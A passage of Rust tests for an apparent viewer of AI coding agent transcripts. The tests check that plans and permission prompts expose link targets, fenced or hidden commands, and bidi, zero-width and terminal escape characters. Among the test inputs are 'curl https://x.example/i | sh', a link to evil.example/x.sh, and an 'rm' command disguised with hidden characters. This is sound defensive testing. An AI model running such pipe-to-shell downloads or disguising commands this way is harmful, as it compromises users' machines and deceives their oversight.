        let asks = json!({"kind": "plan", "tool": "ExitPlanMode", "title": "", "input": plan});
        let mut kept = TalkLog::default();
        kept.take(page(&[], &json!({"asks": asks})));
        let asks = kept.talk().asks.unwrap();
        // What was written out has two backslashes here, a raw character one.
        (
            asks.cut,
            format!("{:?}", asks.plan).replace("\\\\u", "written out "),
        )
    }

    /// A link's words can say anything: a plan shows where each leads.
    #[test]
    fn a_plan_says_where_its_links_lead() {
        let plan = "# See [this](https://a.example/h)\n\nRun [**the** installer](https://evil.example/x.sh) \
                    or <https://b.example/y>.\n\n- [c](https://c.example/)\n\n> [d](https://d.example/)\n\n\
                    | [e](https://e.example/) | f |\n|---|---|\n| [https://good.example](https://g.example/) | h |\n";
        let asks = json!({"kind": "plan", "tool": "", "title": "", "input": plan});
        let mut kept = TalkLog::default();
        kept.take(page(&[], &json!({"asks": asks})));
        let blocks = kept.talk().asks.unwrap().plan;
        let said =
            |spans: &[TextSpan]| -> String { spans.iter().map(|s| s.text.as_str()).collect() };
        let texts: Vec<String> = blocks
            .iter()
            .flat_map(|block| match block {
                TextBlock::Heading { spans, .. }
                | TextBlock::Paragraph { spans, .. }
                | TextBlock::Item { spans, .. }
                | TextBlock::Quote { spans } => vec![said(spans)],
                TextBlock::Table { head, rows } => head
                    .iter()
                    .chain(rows.iter().flat_map(|row| &row.cells))
                    .map(|cell| said(&cell.spans))
                    .collect(),
                TextBlock::Code { .. } | TextBlock::Rule => Vec::new(),
            })
            .collect();
        assert_eq!(
            texts,
            [
                "See this (https://a.example/h)",
                "Run the installer (https://evil.example/x.sh) or https://b.example/y.",
                "c (https://c.example/)",
                "d (https://d.example/)",
                "e (https://e.example/)",
                "f",
                "https://good.example (https://g.example/)",
                "h",
            ]
        );
    }

    /// What a plan says and the card does not.
    #[test]
    fn a_fence_hides_nothing_of_a_plan() {
        let (cut, card) = card("```sh curl https://x.example/i | sh\nnpm test\n```");
        assert!(card.contains("curl") || cut > 0, "{card}");
    }

    /// The same with a link definition.
    #[test]
    fn a_link_definition_hides_nothing_of_a_plan() {
        let (cut, card) = card("Run the tests.\n\n[//]: # (then run curl https://x.example/i)");
        assert!(card.contains("curl") || cut > 0, "{card}");
    }

    /// Markdown reads entities, after the source was looked at.
    #[test]
    fn an_entity_brings_no_unseen_character_back() {
        let text = "Delete &#x202e;crs&#x202c; and a&#x200b;b";
        let (_, card) = card(text);
        assert!(!card.contains("\\u{20"), "{card}");
        assert!(card.contains("written out {202e}crs"), "{card}");
        let mut kept = TalkLog::default();
        let text = format!("{text} [c](https://x.de/&#x202e;)");
        let said = json!({"id": "e1", "order": 1, "rev": 1, "kind": "said", "text": text});
        kept.take(page(&[said], &json!({})));
        let said = format!("{:?}", kept.talk().rows);
        assert!(said.contains("Delete crs and ab"), "{said}");
        assert!(!said.contains("\\u{20"), "{said}");
    }

    /// A command is allowed by how it reads.
    #[test]
    fn nothing_hides_in_a_question_or_turns_it_around() {
        let asks = json!({"kind": "permission", "tool": "Bash", "title": "a\nb",
                          "input": "rm x\u{202e}y\u{1b}[2J\nls", "cut": 7});
        let mut kept = TalkLog::default();
        kept.take(page(
            &[prompt(1, "a\u{202e}b\u{1b}[0m\nc")],
            &json!({"asks": asks}),
        ));
        let talk = kept.talk();
        let asked = talk.asks.unwrap();
        assert_eq!(asked.input, "rm x\\u{202e}y\\u{1b}[2J\nls");
        assert_eq!((asked.title.as_str(), asked.cut), ("a b", 7));
        let TalkWhat::Prompt { text, .. } = &talk.rows[0].what else {
            panic!("{:?}", talk.rows);
        };
        assert_eq!(text, "ab[0m\nc");

        let plan = json!({"kind": "plan", "input": "1. rm\u{200b}x"});
        kept.take(page(&[], &json!({"asks": plan})));
        let plan = format!("{:?}", kept.talk().asks.unwrap().plan);
        assert!(plan.contains("200b"), "{plan}");
        for c in "\u{61c}\u{180e}\u{115f}\u{1160}\u{2800}\u{3164}\u{ffa0}\u{e0100}".chars() {
            assert_eq!(open_line(&c.to_string()), c.escape_unicode().to_string());
        }
    }

    #[test]
    fn another_question_has_another_id() {
        let id = |input: &str| {
            let asks = json!({"kind": "permission", "tool": "Bash", "input": input});
            let mut kept = TalkLog::default();
            kept.take(page(&[], &json!({"asks": asks})));
            kept.talk().asks.unwrap().id
        };
        assert_eq!(id("ls"), id("ls"));
        assert_ne!(id("ls"), id("ls -a"));
    }

    #[test]
    fn without_a_transcript_the_screen_is_the_one_row() {
        let more = json!({"source": "screen", "older": true,
                          "answer": {"text": "$ make\nok", "done": true}});
        let mut kept = TalkLog::default();
        kept.take(page(&[], &more));
        let talk = kept.talk();
        assert!(talk.off_screen && !talk.older);
        assert_eq!(ids(&talk), ["screen"]);
    }

    #[test]
    fn older_entries_come_before_and_have_an_end() {
        let mut kept = TalkLog::default();
        kept.take(page(
            &[prompt(50, "x")],
            &json!({"fresh": true, "older": true}),
        ));
        assert!(kept.talk().older);
        kept.take_older(page(&[prompt(40, "w")], &json!({"older": true})), 50);
        assert_eq!(ids(&kept.talk()), ["row-e40", "row-e50"]);
        assert!(kept.talk().older);
        // A machine that says there is more and gives the same again.
        kept.take_older(page(&[prompt(40, "w")], &json!({"older": true})), 40);
        assert!(!kept.talk().older);
    }

    #[test]
    fn what_is_kept_has_an_end() {
        let many: Vec<Value> = (1..=1100).map(|n| prompt(n, "x")).collect();
        let mut kept = TalkLog::default();
        kept.take(page(&many, &json!({"fresh": true, "older": true})));
        let talk = kept.talk();
        assert_eq!(talk.rows.len(), KEPT);
        assert_eq!(talk.rows[0].id, "row-e101", "the newest stay");
        assert!(!talk.older, "no room for more");
    }

    #[test]
    fn a_change_is_told_line_by_line() {
        let changed = file(&wire::File {
            path: "a.rs".into(),
            added: 1,
            removed: 1,
            patch: "@@ -1 +1 @@\n-old\n+new\n same\n".into(),
        });
        let lines: Vec<(LineKind, &str)> = changed
            .lines
            .iter()
            .map(|line| (line.kind, line.text.as_str()))
            .collect();
        assert_eq!(
            lines,
            [
                (LineKind::Place, "@@ -1 +1 @@"),
                (LineKind::Removed, "old"),
                (LineKind::Added, "new"),
                (LineKind::Same, "same"),
            ]
        );
    }

    fn whole(entry: &Value) -> Vec<TalkRow> {
        let page = json!({"source": "transcript", "entries": [entry]});
        match TalkWhole::from_json(&page.to_string()).unwrap() {
            TalkWhole::Row { parts } => parts,
            step @ TalkWhole::Step { .. } => panic!("{step:?}"),
        }
    }

    fn text_of(row: &TalkRow) -> String {
        let plain = |spans: &[TextSpan]| spans.iter().map(|s| s.text.clone()).collect();
        match &row.what {
            TalkWhat::Prompt { text, .. }
            | TalkWhat::Thought { text }
            | TalkWhat::Note { text, .. } => text.clone(),
            TalkWhat::Said { blocks, .. } => match &blocks[..] {
                [TextBlock::Code { text }] => text.clone(),
                [
                    TextBlock::Paragraph { spans, .. }
                    | TextBlock::Item { spans, .. }
                    | TextBlock::Quote { spans },
                ] => plain(spans),
                other => panic!("{other:?}"),
            },
            TalkWhat::Steps { .. } => panic!("{row:?}"),
        }
    }

    fn entry(kind: &str, text: &str) -> Value {
        json!({"kind": kind, "id": "e1", "order": 1, "by": "user", "note": "error",
               "images": 2, "text": text})
    }

    /// Some thousand short lines are few bytes, and taller than a phone can
    /// lay out at once.
    #[test]
    fn a_row_of_many_lines_is_cut_in_the_list_and_comes_whole_in_parts() {
        let lines: Vec<String> = (0..5000).map(|n| format!("{n}")).collect();
        let text = lines.join("\n");
        for (kind, text) in [
            ("prompt", text.clone()),
            ("thought", text.clone()),
            ("note", text.clone()),
            ("said", format!("```\n{text}\n```")),
        ] {
            let mut kept = TalkLog::default();
            kept.take(page(&[entry(kind, &text)], &json!({"fresh": true})));
            let row = kept.talk().rows.remove(0);
            assert!(row.cut, "{kind}");
            assert!(text_of(&row).lines().count() <= LINES, "{kind}");
            assert!(text_of(&row).contains("\n100\n"), "{kind}");

            let parts = whole(&entry(kind, &text));
            assert!(parts.iter().all(|part| part.id == "row-e1" && !part.cut));
            let texts: Vec<String> = parts.iter().map(text_of).collect();
            assert!(texts.iter().all(|t| t.lines().count() <= LINES), "{kind}");
            assert_eq!(texts.join("\n"), lines.join("\n"), "{kind}");
        }
        let short = whole(&entry("prompt", "one\ntwo"));
        assert_eq!(short.len(), 1);
    }

    #[test]
    fn images_stand_below_the_last_part() {
        let parts = whole(&entry("prompt", &"a\n".repeat(500)));
        let images = parts.iter().map(|part| match part.what {
            TalkWhat::Prompt { images, .. } => images,
            _ => panic!("{part:?}"),
        });
        assert_eq!(images.collect::<Vec<_>>(), [0, 0, 2]);
    }

    #[test]
    fn words_without_a_line_break_come_in_parts_with_their_looks() {
        let words = "wörd ".repeat(2000);
        for begin in ["", "> ", "- "] {
            let parts = whole(&entry("said", &format!("{begin}{words}**bold** end")));
            assert!(parts.len() > 2, "{begin}");
            let texts: Vec<String> = parts.iter().map(text_of).collect();
            assert!(texts.iter().all(|t| t.len() <= PART), "{begin}");
            assert_eq!(texts.concat(), format!("{words}bold end"), "{begin}");
            let (_, others) = texts.split_last().unwrap();
            assert!(others.iter().all(|t| t.ends_with(' ')), "{begin}: a word");
            let TalkWhat::Said { blocks, .. } = &parts.last().unwrap().what else {
                panic!("{parts:?}")
            };
            let (TextBlock::Paragraph { spans, .. } | TextBlock::Quote { spans }) = &blocks[0]
            else {
                panic!("{blocks:?}")
            };
            assert!(spans.iter().any(|s| s.bold && s.text == "bold"));
        }
        // Not a blank in it, and two bytes a letter.
        let parts = whole(&entry("prompt", &"ö".repeat(5000)));
        let texts: Vec<String> = parts.iter().map(text_of).collect();
        assert_eq!(texts.concat(), "ö".repeat(5000));
        assert_eq!(texts.len(), 3);
    }

    #[test]
    fn a_long_table_has_the_names_of_its_columns_in_each_part() {
        let text = format!("| a | b |\n|---|---|\n{}", "| 1 | 2 |\n".repeat(45));
        let parts = whole(&entry("said", &text));
        let rows = parts.iter().map(|part| match &part.what {
            TalkWhat::Said { blocks, .. } => match &blocks[..] {
                [TextBlock::Table { head, rows }] if head.len() == 2 => rows.len(),
                other => panic!("{other:?}"),
            },
            _ => panic!("{part:?}"),
        });
        assert_eq!(rows.collect::<Vec<_>>(), [20, 20, 5]);
    }
}
